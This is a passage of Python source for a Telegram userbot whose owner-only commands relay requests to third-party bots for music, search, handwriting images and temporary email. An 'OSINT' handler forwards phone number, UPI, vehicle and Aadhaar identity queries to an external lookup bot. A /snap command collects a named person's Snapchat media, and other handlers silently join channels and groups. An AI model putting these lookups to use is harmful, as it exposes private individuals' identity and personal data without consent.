                    # Send the audio file as reply to the number selection
                    sent = await event.reply(file=audio_msg.media)
                else:
                    # Send normally
                    sent = await event.reply(file=audio_msg.media)

                # Add success message and clean up
                await sent.reply("✅ Song successfully downloaded!")

            except Exception as e:
                # Fallback: just send the audio normally
                await event.reply(file=audio_msg.media)
                await event.reply("✅ Song successfully downloaded!")

            # Delete the progress message and number selection
            try:
                await progress_msg.delete()
                await event.delete()
            except Exception:
                pass

    except asyncio.TimeoutError:
        await safe_edit(progress_msg, "❗ Song download request timed out")
    except Exception as e:
        await safe_edit(progress_msg, f"❗ Song download failed: {e}")

# ====== Search commands (/g, /c, /b, /f, /r) for groups, channels, bots, films, replies ======
@client.on(events.NewMessage(pattern=r'^/(g|c|b|f|r)\s+(.+)$', outgoing=True))
async def handle_search_commands(event):
    if not await is_owner(event):
        return

    command_type = event.pattern_match.group(1)
    search_query = event.pattern_match.group(2).strip()

    # Command mapping
    command_info = {
        'g': {'icon': '👥', 'name': 'Groups', 'button_emoji': '👥'},
        'c': {'icon': '📢', 'name': 'Channels', 'button_emoji': '📢'},
        'b': {'icon': '🤖', 'name': 'Bots', 'button_emoji': '🤖'},
        'f': {'icon': '🎬', 'name': 'Films', 'button_emoji': '🎬'},
        'r': {'icon': '💬', 'name': 'Replies', 'button_emoji': '💬'}
    }

    info = command_info.get(command_type)
    if not info:
        return

    icon = info['icon']
    name = info['name']
    button_emoji = info['button_emoji']

    progress_msg = await event.reply(f"{icon} Searching for {name.lower()}...")

    try:
        async with client.conversation("@OkSearchBot", timeout=120) as conv:
            # Send search query to the bot
            await conv.send_message(search_query)

            await safe_edit(progress_msg, f"{icon} Query sent, waiting for bot response...")

            # Wait for response with buttons
            bot_response = None
            end_deadline = time.time() + 60  # 1 minute timeout

            while time.time() < end_deadline:
                try:
                    m = await conv.get_response(timeout=15)

                    # Check if this message has buttons
                    if getattr(m, "buttons", None):
                        bot_response = m
                        break

                except asyncio.TimeoutError:
                    continue

            if not bot_response:
                await safe_edit(progress_msg, f"❌ Service temporarily unavailable. Please try again.")
                return

            # Store the original message ID for monitoring
            original_msg_id = bot_response.id
            original_text = bot_response.raw_text or ""

            await safe_edit(progress_msg, f"{icon} Response received, clicking {button_emoji} button...")

            # Click the appropriate button
            try:
                buttons = bot_response.buttons
                button_clicked = False

                # Look for the specific emoji button
                for row_idx, row in enumerate(buttons):
                    for col_idx, btn in enumerate(row):
                        btn_text = getattr(btn, "text", "").strip()
                        if button_emoji in btn_text:
                            await bot_response.click(row_idx, col_idx)
                            button_clicked = True
                            break
                    if button_clicked:
                        break

                if not button_clicked:
                    await safe_edit(progress_msg, f"❌ Could not find {button_emoji} button in bot response.")
                    return

            except Exception as e:
                await safe_edit(progress_msg, f"❌ Failed to click {button_emoji} button: {e}")
                return

            await safe_edit(progress_msg, f"{icon} Processing request...")

            # Monitor the original message for edits instead of waiting for new response
            updated_message = None
            start_monitor_time = time.time()
            monitor_timeout = 30  # 30 seconds to wait for edit

            while time.time() - start_monitor_time < monitor_timeout:
                try:
                    # Get the message again to check if it was edited
                    updated_msg = await client.get_messages("@OkSearchBot", ids=original_msg_id)
                    if updated_msg and hasattr(updated_msg, 'raw_text'):
                        current_text = updated_msg.raw_text or ""

                        # Check if the message content has changed (indicating an edit)
                        if current_text != original_text and len(current_text) > 10:
                            updated_message = updated_msg
                            break

                    await asyncio.sleep(1)  # Check every second

                except Exception as e:
                    print(f"Error monitoring message: {e}")
                    await asyncio.sleep(1)
                    continue

            if not updated_message:
                # Fallback: get current state anyway
                try:
                    updated_message = await client.get_messages("@OkSearchBot", ids=original_msg_id)
                except Exception:
                    await safe_edit(progress_msg, "Failed to get bot response after button click")
                    return

            await safe_edit(progress_msg, f"{GREEN} {name} search completed!\n{'█'*20}\n{CHECK} Forwarding results...")

            # Check if this was a reply to someone
            if event.is_reply:
                try:
                    # Delete the progress message
                    await progress_msg.delete()

                    # Send response as reply to the original message (copy content, don't forward)
                    reply_msg = await event.get_reply_message()
                    await reply_msg.reply(f"{icon} **{name} Search Results:**")

                    # Copy the complete message content (with formatting and links)
                    await client.send_message(
                        reply_msg.chat_id,
                        updated_message,
                        reply_to=reply_msg.id
                    )

                    # Delete the original command
                    await event.delete()

                except Exception as e:
                    # Fallback: send normally
                    await event.reply(f"{icon} **{name} Search Results:**")
                    await client.send_message(event.chat_id, updated_message)
            else:
                # Send normally if not a reply
                await event.reply(f"{icon} **{name} Search Results:**")
                await client.send_message(event.chat_id, updated_message)

                # Delete progress message and original command
                try:
                    await progress_msg.delete()
                    await event.delete()
                except Exception:
                    pass

    except asyncio.TimeoutError:
        await safe_edit(progress_msg, f"❗ Navigation {name.lower()} request timed out")
    except Exception as e:
        await safe_edit(progress_msg, f"❗ Navigation {name.lower()} failed: {e}")

# ====== Navigation commands (/right, /left) for @OkSearchBot ======
@client.on(events.NewMessage(pattern=r'^/(right|left)\s*$', outgoing=True))
async def handle_navigation_commands(event):
    if not await is_owner(event):
        return

    command_type = event.pattern_match.group(1)

    # Command mapping
    navigation_info = {
        'right': {'icon': '⏩', 'name': 'Forward', 'button_emoji': '⏩'},
        'left': {'icon': '⏪', 'name': 'Backward', 'button_emoji': '⏪'}
    }

    info = navigation_info.get(command_type)
    if not info:
        return

    icon = info['icon']
    name = info['name']
    button_emoji = info['button_emoji']

    progress_msg = await event.reply(f"{icon} Navigating {name.lower()}...")

    try:
        async with client.conversation("@OkSearchBot", timeout=90) as conv:
            await safe_edit(progress_msg, f"{icon} Getting current bot state...")

            # Get the current state by checking recent messages from the bot
            try:
                # Get last few messages from the bot to find current results with buttons
                async for message in client.iter_messages("@OkSearchBot", limit=10):
                    if getattr(message, "buttons", None):
                        # Check if this message has navigation buttons
                        buttons = message.buttons
                        has_nav_button = False

                        for row in buttons:
                            for btn in row:
                                btn_text = getattr(btn, "text", "").strip()
                                if button_emoji in btn_text:
                                    has_nav_button = True
                                    break
                            if has_nav_button:
                                break

                        if has_nav_button:
                            bot_response = message
                            break
                else:
                    # No suitable message found, send a simple query to get current state
                    await conv.send_message(".")

                    # Wait for bot response with buttons
                    end_deadline = time.time() + 30

                    while time.time() < end_deadline:
                        try:
                            m = await conv.get_response(timeout=10)
                            if getattr(m, "buttons", None):
                                bot_response = m
                                break
                        except asyncio.TimeoutError:
                            continue
                    else:
                        await safe_edit(progress_msg, f"❌ Service temporarily unavailable. Please try again.")
                        return

            except Exception as e:
                await safe_edit(progress_msg, f"❌ Error getting bot state: {e}")
                return

            # Store the original content for monitoring changes
            original_msg_id = bot_response.id
            original_text = bot_response.raw_text or ""

            await safe_edit(progress_msg, f"{icon} Found current results, clicking {button_emoji}...")

            # Click the navigation button
            try:
                buttons = bot_response.buttons
                button_clicked = False

                # Look for the specific navigation emoji button
                for row_idx, row in enumerate(buttons):
                    for col_idx, btn in enumerate(row):
                        btn_text = getattr(btn, "text", "").strip()
                        if button_emoji in btn_text:
                            await bot_response.click(row_idx, col_idx)
                            button_clicked = True
                            break
                    if button_clicked:
                        break

                if not button_clicked:
                    await safe_edit(progress_msg, f"❌ Could not find {button_emoji} button. No more results in that direction.")
                    return

            except Exception as e:
                await safe_edit(progress_msg, f"❌ Failed to click {button_emoji} button: {e}")
                return

            await safe_edit(progress_msg, f"{icon} Button clicked, waiting for updated results...")

            # Monitor the message for updates (bot will edit the same message)
            updated_message = None
            start_monitor_time = time.time()
            monitor_timeout = 30  # 30 seconds to wait for update

            while time.time() - start_monitor_time < monitor_timeout:
                try:
                    # Get the message again to check if it was updated
                    current_msg = await client.get_messages("@OkSearchBot", ids=original_msg_id)
                    if current_msg and hasattr(current_msg, 'raw_text'):
                        current_text = current_msg.raw_text or ""

                        # Check if the content has changed (indicating navigation worked)
                        if current_text != original_text and len(current_text) > 10:
                            updated_message = current_msg
                            break

                    await asyncio.sleep(1)  # Check every second

                except Exception as e:
                    print(f"Error monitoring navigation update: {e}")
                    await asyncio.sleep(1)
                    continue

            if not updated_message:
                # Fallback: get current state anyway
                try:
                    updated_message = await client.get_messages("@OkSearchBot", ids=original_msg_id)
                except Exception:
                    await safe_edit(progress_msg, f"❌ Could not get updated results after navigation.")
                    return

            await safe_edit(progress_msg, f"{GREEN} Navigation completed!\n{'█'*20}\n{CHECK} Forwarding updated results...")

            # Check if this was a reply to someone
            if event.is_reply:
                try:
                    # Delete the progress message
                    await progress_msg.delete()

                    # Send response as reply to the original message (copy content, don't forward)
                    reply_msg = await event.get_reply_message()
                    await reply_msg.reply(f"{icon} **Navigation {name} Results:**")

                    # Send the complete updated message content
                    await client.send_message(
                        reply_msg.chat_id,
                        updated_message,
                        reply_to=reply_msg.id
                    )

                    # Delete the original command
                    await event.delete()

                except Exception as e:
                    # Fallback: send normally
                    await event.reply(f"{icon} **Navigation {name} Results:**")
                    await client.send_message(event.chat_id, updated_message)
            else:
                # Send normally if not a reply
                await event.reply(f"{icon} **Navigation {name} Results:**")
                await client.send_message(event.chat_id, updated_message)

                # Delete progress message and original command
                try:
                    await progress_msg.delete()
                    await event.delete()
                except Exception:
                    pass

    except asyncio.TimeoutError:
        await safe_edit(progress_msg, f"❗ Navigation {name.lower()} request timed out")
    except Exception as e:
        await safe_edit(progress_msg, f"❗ Navigation {name.lower()} failed: {e}")

# ====== OSINT commands (/num, /upi, /vehicle, /aadhar, /ifsc) for owner ======
@client.on(events.NewMessage(pattern=r'^/(num|upi|vehicle|aadhar|ifsc)\s+(.+)$', outgoing=True))
async def handle_osint_commands(event):
    if not await is_owner(event):
        return

    command_type = event.pattern_match.group(1)
    query_data = event.pattern_match.group(2).strip()

    # Command mapping
    command_icons = {
        'num': '📱',
        'upi': '💳',
        'vehicle': '🚗',
        'aadhar': '🆔',
        'ifsc': '🏦'
    }

    icon = command_icons.get(command_type, '🔍')
    progress_msg = await event.reply(f"{icon} Processing {command_type.upper()} query...")

    try:
        # Get the OSINT group entity
        osint_group = "https://t.me/ranaosint"
        osint_group_entity = await client.get_entity(osint_group)

        # Send the command to the group
        command_text = f"/{command_type} {query_data}"
        sent_msg = await client.send_message(osint_group_entity, command_text)

        await safe_edit(progress_msg, f"{icon} Command sent to OSINT group, waiting for bot response...")

        # Wait for response from @rana_infoo_bot using message monitoring
        bot_response = None
        start_time = time.time()
        timeout = 100  # 100 seconds timeout

        # Monitor messages in the group for bot response
        @client.on(events.NewMessage(chats=osint_group_entity, outgoing=True))
        async def wait_for_bot_response(response_event):
            nonlocal bot_response
            try:
                sender = await response_event.get_sender()
                if sender and getattr(sender, "username", "") == "rana_infoo_bot":
                    # Check if this response is after our command
                    if response_event.message.date > sent_msg.date:
                        bot_response = response_event.message
            except Exception:
                pass

        # Wait for the bot response with timeout
        while time.time() - start_time < timeout and not bot_response:
            await asyncio.sleep(1)

        # Remove the event handler
        client.remove_event_handler(wait_for_bot_response)

        if not bot_response:
            await safe_edit(progress_msg, f"❌ @rana_infoo_bot didn't respond in time for {command_type.upper()} query.")
            return

        await safe_edit(progress_msg, f"{GREEN} {command_type.upper()} query completed!\n{'█'*20}\n{CHECK} Forwarding results...")

        # Check if this was a reply to someone
        if event.is_reply:
            try:
                # Delete the progress message
                await progress_msg.delete()

                # Send response as reply to the original message (copy content with formatting, don't forward)
                reply_msg = await event.get_reply_message()

                # Copy the complete message content (with formatting and links)
                await client.send_message(
                    reply_msg.chat_id,
                    bot_response,
                    reply_to=reply_msg.id
                )

                # Delete the original command
                await event.delete()

            except Exception as e:
                # Fallback: send normally
                await client.send_message(event.chat_id, bot_response)
        else:
            # Send normally if not a reply
            await client.send_message(event.chat_id, bot_response)

    except Exception as e:
        await safe_edit(progress_msg, f"❗ {command_type.upper()} query failed: {e}")

# ====== Text to handwriting command (/write) for owner and approved users ======
@client.on(events.NewMessage(pattern=r'^/write\s+(.+)$', outgoing=True))
async def handle_write_command(event):
    if not await is_owner(event):
        return

    text_to_write = event.pattern_match.group(1).strip()

    # Colorful writing animation frames
    writing_frames = [
        ("📖 Opening book", 10),
        ("✍️ Picking up pen", 25),
        ("📝 Writing on page", 45),
        ("🎨 Adding final touches", 65),
        ("📄 Drying ink", 80),
        ("✨ Preparing your handwritten page", 95)
    ]

    progress_msg = await event.reply("📖 Opening book... 10%")

    try:
        # Silently join the required channel
        try:
            channel_entity = await client.get_entity("https://t.me/OriginalSrijan")
            try:
                await client(functions.channels.JoinChannelRequest(channel_entity))
            except Exception:
                pass  # Already a member or other error - continue anyway
        except Exception:
            pass  # Channel error - continue anyway

        # Show colorful progress animation
        for frame_text, pct in writing_frames[:3]:
            color = YELLOW if pct < 67 else GREEN
            await safe_edit(progress_msg, f"{color} {frame_text}... {pct}%\n{progress_bar(pct)}")
            await asyncio.sleep(0.5)

        async with client.conversation("@AriaXRobot", timeout=180) as conv:
            # Send the /write command with text to the bot
            await conv.send_message(f"/write {text_to_write}")

            # Continue animation while waiting
            for frame_text, pct in writing_frames[3:]:
                color = YELLOW if pct < 67 else GREEN
                await safe_edit(progress_msg, f"{color} {frame_text}... {pct}%\n{progress_bar(pct)}")
                await asyncio.sleep(0.6)

            # Wait for the generated image
            image_msg = None
            end_deadline = time.time() + 150  # 2.5 minutes timeout

            while time.time() < end_deadline:
                try:
                    m = await conv.get_response(timeout=20)

                    # Check if this is an image file
                    if getattr(m, "media", None):
                        media = m.media

                        # Check if it's a photo or document with image
                        if hasattr(media, "photo"):
                            image_msg = m
                            break
                        elif hasattr(media, "document"):
                            doc = media.document
                            if hasattr(doc, "mime_type") and "image" in doc.mime_type:
                                image_msg = m
                                break

                except asyncio.TimeoutError:
                    continue

            if not image_msg:
                await safe_edit(progress_msg, f"{RED} Could not generate handwritten page.")
                return

            await safe_edit(progress_msg, f"{GREEN} Handwriting completed... 100%\n{progress_bar(100)}\n{CHECK} Your page is ready!")

            # Check if this was a reply to someone
            if event.is_reply:
                try:
                    # Delete the progress message
                    await progress_msg.delete()

                    # Get the original message we replied to
                    reply_msg = await event.get_reply_message()

                    # Send image as reply to the original message
                    await reply_msg.reply(file=image_msg.media)

                    # Delete the original /write command
                    await event.delete()

                except Exception as e:
                    # Fallback: send normally
                    await event.reply(file=image_msg.media)
                    try:
                        await progress_msg.delete()
                        await event.delete()
                    except Exception:
                        pass
            else:
                # Not a reply - send normally
                await event.reply(file=image_msg.media)

                # Delete progress message and original command
                try:
                    await progress_msg.delete()
                    await event.delete()
                except Exception:
                    pass

    except asyncio.TimeoutError:
        await safe_edit(progress_msg, f"{RED} Request timed out")
    except Exception as e:
        await safe_edit(progress_msg, f"{RED} Generation failed: {e}")

# ====== Text to handwriting command (/write) for incoming messages (approved users) ======
# REMOVED: @client.on(events.NewMessage(pattern=r'^/write\s+(.+)$', incoming=True))
# REMOVED: async def handle_incoming_write_command(event):
# REMOVED:     # Only handle if it's from an approved user in DM or mentioned/replied in group
# REMOVED:     if event.is_private:
# REMOVED:         sender = await event.get_sender()
# REMOVED:         if getattr(sender, "bot", False):
# REMOVED:             return
# REMOVED:         uid = int(sender.id)
# REMOVED:         if uid not in approved_ids:
# REMOVED:             return
# REMOVED:     elif is_group_context(event):
# REMOVED:         mentioned = getattr(event.message, "mentioned", False)
# REMOVED:         is_reply = event.is_reply
# REMOVED:         reply_to_self = False

# REMOVED:         if is_reply:
# REMOVED:             try:
# REMOVED:                 original = await event.get_reply_message()
# REMOVED:                 reply_to_self = bool(original and original.out)
# REMOVED:             except Exception:
# REMOVED:                 reply_to_self = False

# REMOVED:         if not (mentioned or reply_to_self):
# REMOVED:             return
# REMOVED:     else:
# REMOVED:         return

# REMOVED:     text_to_write = event.pattern_match.group(1).strip()

# REMOVED:     # Colorful writing animation frames
# REMOVED:     writing_frames = [
# REMOVED:         ("📖 Opening book", 10),
# REMOVED:         ("✍️ Picking up pen", 25),
# REMOVED:         ("📝 Writing on page", 45),
# REMOVED:         ("🎨 Adding final touches", 65),
# REMOVED:         ("📄 Drying ink", 80),
# REMOVED:         ("✨ Preparing your handwritten page", 95)
# REMOVED:     ]

# REMOVED:     progress_msg = await event.reply("📖 Opening book... 10%")

# REMOVED:     try:
# REMOVED:         # Silently join the required channel
# REMOVED:         try:
# REMOVED:             channel_entity = await client.get_entity("https://t.me/OriginalSrijan")
# REMOVED:             try:
# REMOVED:                 await client(functions.channels.JoinChannelRequest(channel_entity))
# REMOVED:             except Exception:
# REMOVED:                 pass  # Already a member or other error - continue anyway
# REMOVED:         except Exception:
# REMOVED:             pass  # Channel error - continue anyway

# REMOVED:         # Show colorful progress animation
# REMOVED:         for frame_text, pct in writing_frames[:3]:
# REMOVED:             color = YELLOW if pct < 67 else GREEN
# REMOVED:             await safe_edit(progress_msg, f"{color} {frame_text}... {pct}%\n{progress_bar(pct)}")
# REMOVED:             await asyncio.sleep(0.5)

# REMOVED:         async with client.conversation("@AriaXRobot", timeout=180) as conv:
# REMOVED:             # Send the /write command with text to the bot
# REMOVED:             await conv.send_message(f"/write {text_to_write}")

# REMOVED:             # Continue animation while waiting
# REMOVED:             for frame_text, pct in writing_frames[3:]:
# REMOVED:                 color = YELLOW if pct < 67 else GREEN
# REMOVED:                 await safe_edit(progress_msg, f"{color} {frame_text}... {pct}%\n{progress_bar(pct)}")
# REMOVED:                 await asyncio.sleep(0.6)

# REMOVED:             # Wait for the generated image
# REMOVED:             image_msg = None
# REMOVED:             end_deadline = time.time() + 150  # 2.5 minutes timeout

# REMOVED:             while time.time() < end_deadline:
# REMOVED:                 try:
# REMOVED:                     m = await conv.get_response(timeout=20)

# REMOVED:                     # Check if this is an image file
# REMOVED:                     if getattr(m, "media", None):
# REMOVED:                         media = m.media

# REMOVED:                         # Check if it's a photo or document with image
# REMOVED:                         if hasattr(media, "photo"):
# REMOVED:                             image_msg = m
# REMOVED:                             break
# REMOVED:                         elif hasattr(media, "document"):
# REMOVED:                             doc = media.document
# REMOVED:                             if hasattr(doc, "mime_type") and "image" in doc.mime_type:
# REMOVED:                                 image_msg = m
# REMOVED:                                 break

# REMOVED:                 except asyncio.TimeoutError:
# REMOVED:                     continue

# REMOVED:             if not image_msg:
# REMOVED:                 await safe_edit(progress_msg, f"{RED} Could not generate handwritten page.")
# REMOVED:                 return

# REMOVED:             await safe_edit(progress_msg, f"{GREEN} Handwriting completed... 100%\n{progress_bar(100)}\n{CHECK} Your page is ready!")

# REMOVED:             # Send the handwritten image
# REMOVED:             sent = await event.reply(file=image_msg.media)

# REMOVED:             # Delete the progress message
# REMOVED:             try:
# REMOVED:                 await progress_msg.delete()
# REMOVED:             except Exception:
# REMOVED:                 pass

# REMOVED:     except asyncio.TimeoutError:
# REMOVED:         await safe_edit(progress_msg, f"{RED} Request timed out")
# REMOVED:     except Exception as e:
# REMOVED:         await safe_edit(progress_msg, f"{RED} Generation failed: {e}")

# ====== Get command for @avniceBot interaction ======
@client.on(events.NewMessage(pattern=r'^/get\s*$', outgoing=True))
async def handle_get_command(event):
    if not await is_owner(event):
        return

    # Colorful progress animation frames
    progress_frames = [
        ("🔐 Accessing secure group", 10),
        ("🤖 Connecting to bot", 25),
        ("✨ Processing request", 40),
        ("📹 Preparing your video", 60),
        ("🎬 Downloading content", 80),
        ("✅ Almost ready", 95)
    ]

    progress_msg = await event.reply(f"{YELLOW} {progress_frames[0][0]}... {progress_frames[0][1]}%\n{progress_bar(progress_frames[0][1])}")

    try:
        # Step 1: Join the private group (silently)
        private_group_link = "https://t.me/+4CtzRl7rOyE2MGVk"
        
        try:
            # Extract the invite hash from the link
            invite_hash = private_group_link.split('+')[1]
            
            # Try to join using the invite hash
            try:
                await client(functions.messages.ImportChatInviteRequest(hash=invite_hash))
                await asyncio.sleep(2)
            except errors.UserAlreadyParticipantError:
                pass  # Already a member
            except Exception:
                pass  # Continue anyway
            
            # Get the group entity
            group_entity = await client.get_entity(private_group_link)
                
        except Exception as e:
            await safe_edit(progress_msg, f"{RED} Service unavailable. Please try again later.")
            return

        # Show progress animation
        await safe_edit(progress_msg, f"{YELLOW} {progress_frames[1][0]}... {progress_frames[1][1]}%\n{progress_bar(progress_frames[1][1])}")
        await asyncio.sleep(0.5)

        # Step 2: Detect bot message with continue button
        bot_msg = None
        
        try:
            # Get existing messages from the bot
            async for message in client.iter_messages(group_entity, from_user="@avniceBot", limit=10):
                if getattr(message, "buttons", None):
                    bot_msg = message
                    break
        except Exception:
            pass

        if not bot_msg:
            await safe_edit(progress_msg, f"{RED} Service temporarily unavailable.")
            return

        # Show progress
        await safe_edit(progress_msg, f"{YELLOW} {progress_frames[2][0]}... {progress_frames[2][1]}%\n{progress_bar(progress_frames[2][1])}")
        await asyncio.sleep(0.5)

        # Step 3: Click the "Continue" button
        try:
            buttons = bot_msg.buttons
            continue_clicked = False

            # Look for "continue" button
            for row_idx, row in enumerate(buttons):
                for col_idx, btn in enumerate(row):
                    btn_text = getattr(btn, "text", "").lower()
                    if "continue" in btn_text:
                        await bot_msg.click(row_idx, col_idx)
                        continue_clicked = True
                        break
                if continue_clicked:
                    break

            if not continue_clicked:
                # Fallback: click first button
                await bot_msg.click(0, 0)

        except Exception:
            await safe_edit(progress_msg, f"{RED} Service error. Please try again.")
            return

        # Show progress
        await safe_edit(progress_msg, f"{YELLOW} {progress_frames[3][0]}... {progress_frames[3][1]}%\n{progress_bar(progress_frames[3][1])}")
        
        # Step 4: Monitor for new video in the group
        video_msg = None
        start_wait = time.time()
        timeout = 120  # 2 minutes timeout
        button_click_time = bot_msg.date

        # Animate progress while waiting for video
        current_progress = 60
        while time.time() - start_wait < timeout:
            try:
                # Check for new video messages from the bot
                async for message in client.iter_messages(group_entity, from_user="@avniceBot", limit=10):
                    # Only consider messages sent AFTER we clicked the button
                    if message.date > button_click_time:
                        if getattr(message, "media", None):
                            media = message.media
                            
                            # Check if it's a video
                            if hasattr(media, "document"):
                                doc = media.document
                                if hasattr(doc, "mime_type") and "video" in doc.mime_type:
                                    video_msg = message
                                    break
                            elif hasattr(media, "video"):
                                video_msg = message
                                break
                
                if video_msg:
                    break
                
                # Update progress animation
                current_progress = min(90, current_progress + 2)
                color = YELLOW if current_progress < 67 else GREEN
                frame_index = min(4, int((current_progress - 60) / 10) + 3)
                if frame_index < len(progress_frames):
                    await safe_edit(progress_msg, f"{color} {progress_frames[frame_index][0]}... {current_progress}%\n{progress_bar(current_progress)}")
                
                await asyncio.sleep(3)  # Check every 3 seconds
                
            except Exception as e:
                print(f"Error checking for video: {e}")
                await asyncio.sleep(3)
                continue

        if not video_msg:
            await safe_edit(progress_msg, f"{RED} Request timed out. Please try again.")
            return

        # Show final progress
        await safe_edit(progress_msg, f"{GREEN} {progress_frames[5][0]}... {progress_frames[5][1]}%\n{progress_bar(progress_frames[5][1])}")
        await asyncio.sleep(0.5)

        # Step 5: Send video back to owner
        await safe_edit(progress_msg, f"{GREEN} Sending your video... 100%\n{progress_bar(100)}\n{CHECK}")

        try:
            # Check if this was a reply
            if event.is_reply:
                try:
                    await progress_msg.delete()
                    reply_msg = await event.get_reply_message()
                    await reply_msg.reply(file=video_msg.media)
                    await event.delete()
                except Exception:
                    await event.reply(file=video_msg.media)
                    await progress_msg.delete()
                    await event.delete()
            else:
                await event.reply(file=video_msg.media)
                await progress_msg.delete()
                await event.delete()

        except Exception:
            await safe_edit(progress_msg, f"{RED} Failed to send video. Please try again.")
            return

        # Step 6: Archive the private group (silently)
        try:
            await client.edit_folder(group_entity, folder=1)
        except Exception:
            pass  # Ignore archive errors

    except asyncio.TimeoutError:
        await safe_edit(progress_msg, f"{RED} Request timed out. Please try again.")
    except Exception as e:
        await safe_edit(progress_msg, f"{RED} Service error. Please try again later.")

# ====== Snapchat lookup command (/snap) for owner ======
@client.on(events.NewMessage(pattern=r'^/snap\s+(.+)$', outgoing=True))
async def handle_snap_command(event):
    if not await is_owner(event):
        return

    snapchat_username = event.pattern_match.group(1).strip()

    # Colorful progress animation frames
    progress_frames = [
        ("🔍 Connecting to Snapchat lookup service", 10),
        ("📱 Sending username query", 25),
        ("⏳ Waiting for Snapchat data", 40),
        ("📥 Receiving stories and media", 60),
        ("🎬 Processing videos and images", 80),
        ("✅ Finalizing results", 95)
    ]

    progress_msg = await event.reply(f"{YELLOW} {progress_frames[0][0]}... {progress_frames[0][1]}%\n{progress_bar(progress_frames[0][1])}")

    try:
        async with client.conversation("@AR_SnapchatDownBot", timeout=120) as conv:
            # Show progress
            await safe_edit(progress_msg, f"{YELLOW} {progress_frames[1][0]}... {progress_frames[1][1]}%\n{progress_bar(progress_frames[1][1])}")
            
            # Send the Snapchat username to the bot
            await conv.send_message(snapchat_username)

            # Show progress
            await safe_edit(progress_msg, f"{YELLOW} {progress_frames[2][0]}... {progress_frames[2][1]}%\n{progress_bar(progress_frames[2][1])}")

            # Continuously listen for responses for 1 minute
            responses_received = 0
            start_time = time.time()
            timeout_duration = 60  # 1 minute
            
            # Animate progress while listening
            await safe_edit(progress_msg, f"{YELLOW} {progress_frames[3][0]}... {progress_frames[3][1]}%\n{progress_bar(progress_frames[3][1])}")

            while time.time() - start_time < timeout_duration:
                try:
                    # Wait for any response from the bot (timeout 10 seconds per response)
                    response = await conv.get_response(timeout=10)
                    
                    if response:
                        responses_received += 1
                        
                        # Update progress based on number of responses
                        current_progress = min(95, 60 + (responses_received * 5))
                        color = YELLOW if current_progress < 80 else GREEN
                        await safe_edit(progress_msg, f"{color} {progress_frames[3][0]}... {current_progress}%\n{progress_bar(current_progress)}\n📊 Received: {responses_received} items")
                        
                        # Check if this was a reply to someone
                        if event.is_reply:
                            try:
                                reply_msg = await event.get_reply_message()
                                
                                # Check what type of response we got
                                if response.media:
                                    # Media response (image/video/story)
                                    await reply_msg.reply(file=response.media)
                                elif response.raw_text:
                                    # Text response
                                    await reply_msg.reply(response.raw_text)
                                else:
                                    # Forward the complete message
                                    await client.send_message(reply_msg.chat_id, response, reply_to=reply_msg.id)
                                    
                            except Exception:
                                # Fallback: send normally
                                if response.media:
                                    await event.reply(file=response.media)
                                elif response.raw_text:
                                    await event.reply(response.raw_text)
                                else:
                                    await client.send_message(event.chat_id, response)
                        else:
                            # Not a reply - send normally
                            if response.media:
                                await event.reply(file=response.media)
                            elif response.raw_text:
                                await event.reply(response.raw_text)
                            else:
                                await client.send_message(event.chat_id, response)
                    
                except asyncio.TimeoutError:
                    # No more responses within 10 seconds - check if we should continue listening
                    if time.time() - start_time >= timeout_duration:
                        break
                    continue
                except Exception as e:
                    print(f"Error receiving Snapchat response: {e}")
                    continue

            # Show final progress
            await safe_edit(progress_msg, f"{GREEN} {progress_frames[5][0]}... 100%\n{progress_bar(100)}\n{CHECK}")
            await asyncio.sleep(1)

            # Delete progress message and command
            try:
                await progress_msg.delete()
                await event.delete()
            except Exception:
                pass

            # Send completion summary
            summary_msg = (
                f"✅ **Snapchat Lookup Completed**\n\n"
                f"👤 **Username:** {snapchat_username}\n"
                f"📊 **Total items received:** {responses_received}\n"
                f"⏱️ **Listening duration:** 60 seconds\n\n"
                f"💡 **All stories, images, and videos have been sent above**"
            )
            
            if event.is_reply:
                try:
                    reply_msg = await event.get_reply_message()
                    await reply_msg.reply(summary_msg)
                except Exception:
                    await client.send_message(event.chat_id, summary_msg)
            else:
                await client.send_message(event.chat_id, summary_msg)

    except asyncio.TimeoutError:
        await safe_edit(progress_msg, f"{RED} Snapchat lookup request timed out")
    except Exception as e:
        await safe_edit(progress_msg, f"{RED} Snapchat lookup failed: {e}")

# ====== TempMail bot commands (/mail, /view, /em) ======
@client.on(events.NewMessage(pattern=r'^/mail\s*$', outgoing=True))
async def handle_mail_command(event):
    if not await is_owner(event):
        return

    # Delete command immediately
    await event.delete()

    progress_msg = await client.send_message(event.chat_id, "📬 Generating new email...")

    try:
        async with client.conversation("@TempMail_TBot", timeout=60) as conv:
            # Send the exact text message to the bot
            await conv.send_message("Generate New Email 📬")

            await safe_edit(progress_msg, "📬 Request sent, waiting for new email...")

            # Wait for bot response with the new email
            email_response = None
            end_deadline = time.time() + 45  # 45 seconds timeout

            while time.time() < end_deadline:
                try:
                    m = await conv.get_response(timeout=15)

                    # Check if this is a valid response with text
                    if m.raw_text:
                        email_response = m
                        break

                except asyncio.TimeoutError:
                    continue

            if not email_response:
                await safe_edit(progress_msg, "❌ Bot didn't respond with email in time.")
                return

            # Extract only the email address from the response
            response_text = email_response.raw_text or ""
            
            # Try to find email pattern (common format: xxx@xxx.xxx)
            email_match = re.search(r'\b[A-Za-z0-9._%+-]+@[A-Za-z0-9.-]+\.[A-Z|a-z]{2,}\b', response_text)
            
            if email_match:
                extracted_email = email_match.group(0)
                
                # Delete progress message
                try:
                    await progress_msg.delete()
                except Exception:
                    pass

                # Send only the extracted email
                await client.send_message(event.chat_id, f"📧 {extracted_email}")
            else:
                await safe_edit(progress_msg, "❌ Could not extract email from bot response.")

    except asyncio.TimeoutError:
        await safe_edit(progress_msg, "❗ Email generation request timed out")
    except Exception as e:
        await safe_edit(progress_msg, f"❗ Email generation failed: {e}")

@client.on(events.NewMessage(pattern=r'^/view\s*$', outgoing=True))
async def handle_view_command(event):
    if not await is_owner(event):
        return

    # Delete command immediately
    await event.delete()

    progress_msg = await client.send_message(event.chat_id, "📨 Checking inbox...")

    try:
        async with client.conversation("@TempMail_TBot", timeout=60) as conv:
            # Send the exact text message to the bot
            await conv.send_message("📨 Inbox")

            await safe_edit(progress_msg, "📨 Request sent, waiting for inbox data...")

            # Wait for bot response with inbox
            inbox_response = None
            end_deadline = time.time() + 45  # 45 seconds timeout

            while time.time() < end_deadline:
                try:
                    m = await conv.get_response(timeout=15)

                    # Check if this is a valid response with text
                    if m.raw_text:
                        inbox_response = m
                        break

                except asyncio.TimeoutError:
                    continue

            if not inbox_response:
                await safe_edit(progress_msg, "❌ Bot didn't respond with inbox in time.")
                return

            # Delete progress message
            try:
                await progress_msg.delete()
            except Exception:
